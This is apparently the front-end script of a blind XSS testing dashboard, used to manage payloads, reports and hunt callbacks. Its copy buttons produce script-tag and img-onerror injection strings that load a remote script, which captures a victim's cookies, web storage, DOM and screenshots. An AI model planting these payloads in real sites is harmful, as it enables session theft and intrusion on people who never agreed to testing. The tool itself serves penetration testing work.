(() => {
 const API = window.API || '';
 let payloads = [];
 let reports = [];
 let reportsTotal = 0;
 let reportsPage = 1;
 const REPORTS_PER_PAGE = 25;
 let selectedPayloadFilter = '';
 let selectedReport = null;
 let huntCallbacks = [];
 let huntWaiting = 0;

 // window.apiFetch/apiPost/apiPatch/apiDelete return parsed JSON and throw
 // on HTTP errors (they are not fetch()): never call .json() on them.
 function bxssError(what, e) {
  if (typeof window.showToast === 'function') window.showToast('error', what, (e && e.message) || String(e));
 }
 async function bxssConfirm(msg) {
  return typeof window.uiConfirm === 'function' ? window.uiConfirm(msg) : confirm(msg);
 }

 async function loadBlindXSSPage() {
  await loadPayloads();
  await loadReports();
  await loadHuntCallbacks();
  render();
 }

 async function loadHuntCallbacks() {
  try {
   const data = (await window.apiFetch('/api/bxss/callbacks')) || {};
   huntCallbacks = data.callbacks || [];
   huntWaiting = data.waiting || 0;
  } catch (e) { huntCallbacks = []; huntWaiting = 0; bxssError('Could not load the callbacks of hunts', e); }
 }

 async function loadPayloads() {
  try {
   payloads = (await window.apiFetch('/api/bxss/payloads')) || [];
  } catch (e) { payloads = []; bxssError('Could not load payloads', e); }
 }

 async function loadReports() {
  try {
   let url = `/api/bxss/reports?limit=${REPORTS_PER_PAGE}&offset=${(reportsPage - 1) * REPORTS_PER_PAGE}`;
   if (selectedPayloadFilter) url += `&payload_id=${encodeURIComponent(selectedPayloadFilter)}`;
   const data = (await window.apiFetch(url)) || {};
   reports = data.reports || [];
   reportsTotal = data.total || 0;
  } catch (e) { reports = []; reportsTotal = 0; bxssError('Could not load reports', e); }
 }

 function render() {
  const el = document.getElementById('view-blind-xss');
  if (!el) return;
  el.innerHTML = `
   <div class="view-header" style="display:flex;align-items:center;gap:12px;margin-bottom:16px;flex-wrap:wrap">
    <h2 style="margin:0;font-size:18px;font-weight:600">Blind XSS</h2>
    <button class="btn btn-primary btn-sm" id="bxss-new-payload">+ New Payload</button>
   </div>
   <div style="display:flex;flex-wrap:wrap;gap:16px;min-height:400px">
    <div style="flex:1 1 340px">
     <div class="card" style="padding:12px">
      <h3 style="margin:0 0 10px;font-size:14px;font-weight:600">Payloads</h3>
      <div id="bxss-payloads-list">${renderPayloadsList()}</div>
     </div>
    </div>
    <div style="flex:999 1 480px;min-width:0">
     <div class="card" style="padding:12px">
      <div style="display:flex;align-items:center;gap:10px;margin-bottom:10px">
       <h3 style="margin:0;font-size:14px;font-weight:600">Reports</h3>
       <span style="color:var(--text-muted);font-size:12px">${reportsTotal} total</span>
       <select id="bxss-filter-payload" class="search-input" style="width:auto;font-size:12px;padding:4px 8px;margin-left:auto">
        <option value="">All payloads</option>
        ${payloads.map(p => `<option value="${esc(p.id)}"${selectedPayloadFilter === p.id ? ' selected' : ''}>${esc(p.name)}</option>`).join('')}
       </select>
      </div>
      <div id="bxss-reports-list">${renderReportsList()}</div>
      ${renderPagination()}
     </div>
     <div id="bxss-report-detail" class="card" style="padding:12px;margin-top:12px;display:${selectedReport ? 'block' : 'none'}">
      ${selectedReport ? renderReportDetail(selectedReport) : ''}
     </div>
     <div class="card" id="bxss-hunts" style="padding:12px;margin-top:12px">${renderHuntCallbacks()}</div>
    </div>
   </div>
   <div id="bxss-modal-overlay" style="display:none;position:fixed;inset:0;background:rgba(0,0,0,.5);z-index:1000;align-items:center;justify-content:center">
    <div class="card" id="bxss-modal" style="padding:20px;width:500px;max-height:80vh;overflow:auto"></div>
   </div>`;
  wireEvents();
 }

 function renderPayloadsList() {
  if (!payloads.length) return `<p style="color:var(--text-muted);font-size:13px">No payloads yet. Create one to get started.</p>`;
  return payloads.map(p => {
   const baseURL = `${location.origin}/bxss/p/${encodeURIComponent(p.id)}`;
   return `<div class="bxss-payload-card" data-id="${esc(p.id)}" style="border:1px solid var(--border);border-radius:8px;padding:10px;margin-bottom:8px;cursor:pointer;transition:background .15s">
    <div style="display:flex;align-items:center;gap:8px">
     <span style="font-weight:600;font-size:13px;flex:1">${esc(p.name)}</span>
     <span class="badge ${p.paused ? 'badge-muted' : 'badge-success'}" style="font-size:10px">${p.paused ? 'Paused' : 'Active'}</span>
    </div>
    <div style="font-size:11px;color:var(--text-muted);margin-top:4px">Fires: ${p.fire_count || 0}</div>
    <div style="margin-top:6px;display:flex;gap:4px;flex-wrap:wrap">
     <button class="btn btn-ghost btn-xs bxss-copy-script" data-url="${esc(baseURL)}" title="Copy script tag">Script</button>
     <button class="btn btn-ghost btn-xs bxss-copy-img" data-url="${esc(baseURL)}" title="Copy img tag">Img</button>
     <button class="btn btn-ghost btn-xs bxss-copy-url" data-url="${esc(baseURL)}" title="Copy URL">URL</button>
     <button class="btn btn-ghost btn-xs bxss-edit" data-id="${esc(p.id)}" title="Edit">Edit</button>
     <button class="btn btn-ghost btn-xs bxss-toggle" data-id="${esc(p.id)}" title="${p.paused ? 'Resume' : 'Pause'}">${p.paused ? 'Resume' : 'Pause'}</button>
     <button class="btn btn-ghost btn-xs bxss-delete-payload" data-id="${esc(p.id)}" title="Delete" style="color:var(--danger)">Del</button>
    </div>
   </div>`;
  }).join('');
 }

 function renderReportsList() {
  if (!reports.length) return '<p style="color:var(--text-muted);font-size:13px">No reports yet.</p>';
  return `<div style="display:flex;flex-direction:column;gap:4px">${reports.map(r => `
   <div class="bxss-report-row" data-id="${esc(r.id)}" style="display:flex;align-items:center;gap:8px;padding:8px;border-radius:6px;cursor:pointer;border:1px solid var(--border);font-size:12px;transition:background .15s">
    <span style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="${esc(r.uri)}">${esc(r.uri)}</span>
    <span style="color:var(--text-muted);white-space:nowrap">${esc(r.payload_name || r.payload_id)}</span>
    ${r.is_duplicate ? '<span class="badge badge-muted" style="font-size:10px">Dup</span>' : ''}
    <span style="color:var(--text-muted);white-space:nowrap;font-size:11px">${timeAgo(r.created_at)}</span>
    <button class="btn btn-ghost btn-xs bxss-delete-report" data-id="${esc(r.id)}" style="color:var(--danger)" title="Delete">x</button>
   </div>`).join('')}</div>`;
 }

 // Addresses a hunt placed to prove a blind bug, not only XSS. Everything in a
 // hit is written by whoever sent it.
 function renderHuntCallbacks() {
  const waiting = huntWaiting === 1 ? '1 address waits for a first hit.' : `${huntWaiting} addresses wait for a first hit.`;
  return `<div style="display:flex;align-items:center;gap:10px;margin-bottom:10px">
    <h3 style="margin:0;font-size:14px;font-weight:600">From hunts</h3>
    <span style="color:var(--text-muted);font-size:12px">${waiting}</span>
   </div>
   ${huntCallbacks.length ? huntCallbacks.map(renderHuntCallback).join('') : '<p style="color:var(--text-muted);font-size:13px">Nothing has arrived for a hunt yet.</p>'}`;
 }

 function renderHuntCallback(cb) {
  const hits = cb.hits || [];
  const best = hits[0] || {}; // the one that proves most comes first
  return `<div style="padding:8px;border-radius:6px;border:1px solid var(--border);font-size:12px;margin-bottom:4px">
   <div style="display:flex;align-items:center;gap:8px">
    <span style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="${esc(huntHitText(best))}">${esc(huntHitText(best))}</span>
    ${best.own ? '<span class="badge badge-muted" style="font-size:10px" title="The hunt opened it itself, so it proves nothing">Own test</span>' : ''}
    <a href="${esc(cb.link)}" style="color:var(--accent-cyan);white-space:nowrap">${esc(cb.hunt)}</a>
    <span style="color:var(--text-muted);white-space:nowrap;font-size:11px">${timeAgo(cb.last_hit)}</span>
   </div>
   ${cb.note ? `<div style="color:var(--text-muted);margin-top:4px;word-break:break-word">${esc(cb.note)}</div>` : ''}
   <details style="margin-top:4px"><summary style="cursor:pointer;color:var(--text-muted)">${hits.length}${cb.more ? '+' : ''} ${hits.length === 1 && !cb.more ? 'hit' : 'hits'}</summary>
    ${hits.map(h => `<div style="border-top:1px solid var(--border);padding:6px 0;display:grid;grid-template-columns:120px 1fr;gap:4px 12px">
     ${detailRow('Time', new Date(h.at * 1000).toLocaleString())}
     ${detailRow('What', huntHitText(h) + (h.own ? ' (own test)' : ''))}
     ${detailRow('IP', h.source)}
     ${h.user_agent ? detailRow('User-Agent', h.user_agent) : ''}
     ${h.headers ? detailRow('Headers', h.headers.join('\n')) : ''}
     ${h.body ? detailRow('Body', h.body) : ''}
    </div>`).join('')}
   </details>
  </div>`;
 }

 function huntHitText(h) {
  if (h.kind === 'page') return `Script ran on ${h.page}`;
  if (h.kind === 'script') return 'Script loaded';
  return `${h.method || 'Request'} ${h.path || ''}`;
 }

 function renderPagination() {
  const pages = Math.ceil(reportsTotal / REPORTS_PER_PAGE);
  if (pages <= 1) return '';
  return `<div style="display:flex;gap:6px;margin-top:10px;justify-content:center;font-size:12px">
   ${reportsPage > 1 ? `<button class="btn btn-ghost btn-xs bxss-page" data-page="${reportsPage - 1}">Prev</button>` : ''}
   <span style="color:var(--text-muted)">${reportsPage} / ${pages}</span>
   ${reportsPage < pages ? `<button class="btn btn-ghost btn-xs bxss-page" data-page="${reportsPage + 1}">Next</button>` : ''}
  </div>`;
 }

 function renderReportDetail(r) {
  return `<div style="display:flex;align-items:center;gap:8px;margin-bottom:12px">
   <h3 style="margin:0;font-size:14px;font-weight:600">Report Detail</h3>
   <span style="color:var(--text-muted);font-size:11px">${new Date(r.created_at * 1000).toLocaleString()}</span>
   <button class="btn btn-ghost btn-xs" id="bxss-close-detail" style="margin-left:auto">Close</button>
  </div>
  ${!isAdmin() ? '<div style="font-size:11px;color:var(--text-muted);margin-bottom:8px">Captured cookies and storage are masked for members.</div>' : ''}
  <div style="display:grid;grid-template-columns:120px 1fr;gap:6px 12px;font-size:12px">
   ${detailRow('URI', r.uri)}
   ${detailRow('IP', r.ip)}
   ${detailRow('Origin', r.origin)}
   ${detailRow('Referer', r.referer)}
   ${detailRow('User-Agent', r.user_agent)}
   ${detailRow('Payload', r.payload_name || r.payload_id)}
   ${r.cookies ? detailRow('Cookies', r.cookies) : ''}
   ${r.local_storage ? detailRow('localStorage', r.local_storage) : ''}
   ${r.session_storage ? detailRow('sessionStorage', r.session_storage) : ''}
   ${r.extra ? detailRow('Extra', r.extra) : ''}
  </div>
  ${r.dom ? `<details style="margin-top:10px"><summary style="cursor:pointer;font-size:12px;font-weight:600">DOM (${(r.dom.length / 1024).toFixed(1)} KB)</summary><pre style="max-height:300px;overflow:auto;font-size:11px;background:var(--bg-inset);padding:8px;border-radius:6px;white-space:pre-wrap">${esc(r.dom.substring(0, 50000))}</pre></details>` : ''}
  ${safeScreenshot(r.screenshot) ? `<details style="margin-top:10px"><summary style="cursor:pointer;font-size:12px;font-weight:600">Screenshot</summary><img src="${esc(r.screenshot)}" style="max-width:100%;border-radius:6px;margin-top:6px" /></details>` : ''}`;
 }

 function detailRow(label, val) {
  return `<div style="color:var(--text-muted);font-weight:600">${esc(label)}</div><div style="word-break:break-all;white-space:pre-wrap">${esc(val || '-')}</div>`;
 }

 function showModal(html) {
  const overlay = document.getElementById('bxss-modal-overlay');
  const modal = document.getElementById('bxss-modal');
  if (!overlay || !modal) return;
  modal.innerHTML = html;
  overlay.style.display = 'flex';
  overlay.onclick = e => { if (e.target === overlay) closeModal(); };
 }

 function closeModal() {
  const overlay = document.getElementById('bxss-modal-overlay');
  if (overlay) overlay.style.display = 'none';
 }

 function payloadForm(p) {
  const isEdit = !!(p && p.id);
  return `<h3 style="margin:0 0 12px;font-size:16px">${isEdit ? 'Edit' : 'New'} Payload</h3>
   <label style="font-size:12px;font-weight:600;display:block;margin-bottom:4px">Name</label>
   <input class="search-input" id="bxss-f-name" value="${esc(p?.name || '')}" style="width:100%;margin-bottom:10px" />
   <div style="display:flex;flex-wrap:wrap;gap:12px;margin-bottom:10px">
    <label style="font-size:12px"><input type="checkbox" id="bxss-f-dom" ${p?.collect_dom !== false ? 'checked' : ''} /> Collect DOM</label>
    <label style="font-size:12px"><input type="checkbox" id="bxss-f-screenshot" ${p?.collect_screenshot ? 'checked' : ''} /> Screenshot</label>
    <label style="font-size:12px"><input type="checkbox" id="bxss-f-cookies" ${p?.collect_cookies !== false ? 'checked' : ''} /> Cookies</label>
    <label style="font-size:12px"><input type="checkbox" id="bxss-f-storage" ${p?.collect_storage !== false ? 'checked' : ''} /> Storage</label>
   </div>
   <label style="font-size:12px;font-weight:600;display:block;margin-bottom:4px">Allow origins (one per line, empty = all)</label>
   <textarea class="search-input" id="bxss-f-allow" rows="2" style="width:100%;margin-bottom:10px;font-size:12px">${(p?.allow_origins || []).join('\n')}</textarea>
   <label style="font-size:12px;font-weight:600;display:block;margin-bottom:4px">Deny origins (one per line)</label>
   <textarea class="search-input" id="bxss-f-deny" rows="2" style="width:100%;margin-bottom:10px;font-size:12px">${(p?.deny_origins || []).join('\n')}</textarea>
   <label style="font-size:12px;font-weight:600;display:block;margin-bottom:4px">Dedup on (comma-separated: uri, ip, cookies, referer, user_agent, origin)</label>
   <input class="search-input" id="bxss-f-dedup" value="${(p?.dedup_on || ['uri']).join(', ')}" style="width:100%;margin-bottom:10px" />
   <label style="font-size:12px;font-weight:600;display:block;margin-bottom:4px">Custom JS (runs in victim context)</label>
   <textarea class="search-input" id="bxss-f-customjs" rows="3" style="width:100%;margin-bottom:12px;font-family:var(--font-mono);font-size:11px">${esc(p?.custom_js || '')}</textarea>
   <div style="display:flex;gap:8px;justify-content:flex-end">
    <button class="btn btn-ghost btn-sm" id="bxss-modal-cancel">Cancel</button>
    <button class="btn btn-primary btn-sm" id="bxss-modal-save" data-id="${p?.id || ''}">${isEdit ? 'Save' : 'Create'}</button>
   </div>`;
 }

 function readForm() {
  return {
   name: document.getElementById('bxss-f-name')?.value || 'Untitled',
   collect_dom: document.getElementById('bxss-f-dom')?.checked ?? true,
   collect_screenshot: document.getElementById('bxss-f-screenshot')?.checked ?? false,
   collect_cookies: document.getElementById('bxss-f-cookies')?.checked ?? true,
   collect_storage: document.getElementById('bxss-f-storage')?.checked ?? true,
   allow_origins: (document.getElementById('bxss-f-allow')?.value || '').split('\n').map(s => s.trim()).filter(Boolean),
   deny_origins: (document.getElementById('bxss-f-deny')?.value || '').split('\n').map(s => s.trim()).filter(Boolean),
   dedup_on: (document.getElementById('bxss-f-dedup')?.value || '').split(',').map(s => s.trim()).filter(Boolean),
   custom_js: document.getElementById('bxss-f-customjs')?.value || '',
  };
 }

 function wireEvents() {
  const el = document.getElementById('view-blind-xss');
  if (!el) return;
  el.querySelector('#bxss-new-payload')?.addEventListener('click', () => {
   showModal(payloadForm({ collect_dom: true, collect_cookies: true, collect_storage: true }));
   wireModalEvents();
  });
  el.querySelector('#bxss-filter-payload')?.addEventListener('change', async e => {
   selectedPayloadFilter = e.target.value;
   reportsPage = 1;
   await loadReports();
   document.getElementById('bxss-reports-list').innerHTML = renderReportsList();
  });
  el.querySelector('#bxss-close-detail')?.addEventListener('click', () => {
   selectedReport = null;
   const d = document.getElementById('bxss-report-detail');
   if (d) { d.style.display = 'none'; d.innerHTML = ''; }
  });
  el.querySelectorAll('.bxss-copy-script').forEach(btn => btn.addEventListener('click', e => {
   e.stopPropagation();
   const url = btn.dataset.url;
   navigator.clipboard.writeText(`"><script src="${url}"></script>`);
   btn.textContent = 'Copied!'; setTimeout(() => btn.textContent = 'Script', 1500);
  }));
  el.querySelectorAll('.bxss-copy-img').forEach(btn => btn.addEventListener('click', e => {
   e.stopPropagation();
   const url = btn.dataset.url;
   navigator.clipboard.writeText(`"><img src=x onerror="var s=document.createElement('script');s.src='${url}';document.head.appendChild(s)">`);
   btn.textContent = 'Copied!'; setTimeout(() => btn.textContent = 'Img', 1500);
  }));
  el.querySelectorAll('.bxss-copy-url').forEach(btn => btn.addEventListener('click', e => {
   e.stopPropagation();
   navigator.clipboard.writeText(btn.dataset.url);
   btn.textContent = 'Copied!'; setTimeout(() => btn.textContent = 'URL', 1500);
  }));
  el.querySelectorAll('.bxss-edit').forEach(btn => btn.addEventListener('click', e => {
   e.stopPropagation();
   const p = payloads.find(x => x.id === btn.dataset.id);
   if (p) { showModal(payloadForm(p)); wireModalEvents(); }
  }));
  el.querySelectorAll('.bxss-toggle').forEach(btn => btn.addEventListener('click', async e => {
   e.stopPropagation();
   try { await window.apiPost(`/api/bxss/payloads/${encodeURIComponent(btn.dataset.id)}/toggle`, {}); } catch (err) { bxssError('Could not pause/resume', err); }
   await loadPayloads();
   document.getElementById('bxss-payloads-list').innerHTML = renderPayloadsList();
   wireEvents();
  }));
  el.querySelectorAll('.bxss-delete-payload').forEach(btn => btn.addEventListener('click', async e => {
   e.stopPropagation();
   if (!await bxssConfirm('Delete this payload and all its reports?')) return;
   try { await window.apiDelete(`/api/bxss/payloads/${encodeURIComponent(btn.dataset.id)}`); } catch (err) { bxssError('Could not delete the payload', err); }
   await loadPayloads();
   await loadReports();
   render();
  }));
  el.querySelectorAll('.bxss-report-row').forEach(row => row.addEventListener('click', async e => {
   if (e.target.closest('.bxss-delete-report')) return;
   const id = row.dataset.id;
   try {
    selectedReport = await window.apiFetch(`/api/bxss/reports/${encodeURIComponent(id)}`);
    const d = document.getElementById('bxss-report-detail');
    if (d) { d.style.display = 'block'; d.innerHTML = renderReportDetail(selectedReport); }
    el.querySelector('#bxss-close-detail')?.addEventListener('click', () => {
     selectedReport = null;
     const d = document.getElementById('bxss-report-detail');
     if (d) { d.style.display = 'none'; d.innerHTML = ''; }
    });
   } catch (err) { bxssError('Could not open the report', err); }
  }));
  el.querySelectorAll('.bxss-delete-report').forEach(btn => btn.addEventListener('click', async e => {
   e.stopPropagation();
   try { await window.apiDelete(`/api/bxss/reports/${encodeURIComponent(btn.dataset.id)}`); } catch (err) { bxssError('Could not delete the report', err); }
   await loadReports();
   document.getElementById('bxss-reports-list').innerHTML = renderReportsList();
   wireEvents();
  }));
  el.querySelectorAll('.bxss-page').forEach(btn => btn.addEventListener('click', async () => {
   reportsPage = parseInt(btn.dataset.page);
   await loadReports();
   document.getElementById('bxss-reports-list').innerHTML = renderReportsList();
   wireEvents();
  }));
 }

 function wireModalEvents() {
  document.getElementById('bxss-modal-cancel')?.addEventListener('click', closeModal);
  document.getElementById('bxss-modal-save')?.addEventListener('click', async () => {
   const id = document.getElementById('bxss-modal-save')?.dataset.id;
   const data = readForm();
   try {
    if (id) await window.apiPatch(`/api/bxss/payloads/${encodeURIComponent(id)}`, data);
    else await window.apiPost('/api/bxss/payloads', data);
   } catch (err) { bxssError('Could not save the payload', err); return; }
   closeModal();
   await loadPayloads();
   document.getElementById('bxss-payloads-list').innerHTML = renderPayloadsList();
   wireEvents();
  });
 }

 function timeAgo(ts) {
  const s = Math.floor(Date.now() / 1000 - ts);
  if (s < 60) return 'just now';
  if (s < 3600) return Math.floor(s / 60) + 'm ago';
  if (s < 86400) return Math.floor(s / 3600) + 'h ago';
  return Math.floor(s / 86400) + 'd ago';
 }

 // Report fields come from the page that fired the payload (attacker- or
 // victim-controlled), and some land in attributes: escape quotes too.
 // Only an inline raster image renders as the screenshot (never a URL the
 // capture chose, which the browser would fetch).
 function safeScreenshot(v) {
  return typeof v === 'string' && /^data:image\/(png|jpe?g|webp|gif);base64,[A-Za-z0-9+/=\s]+$/.test(v);
 }

 // Members create, edit, pause and delete payloads and reports like the
 // admin; only the captured cookies and storage stay masked for them.
 function isAdmin() { return typeof window.isAdminUser !== 'function' || window.isAdminUser(); }

 window.loadBlindXSSPage = loadBlindXSSPage;
})();
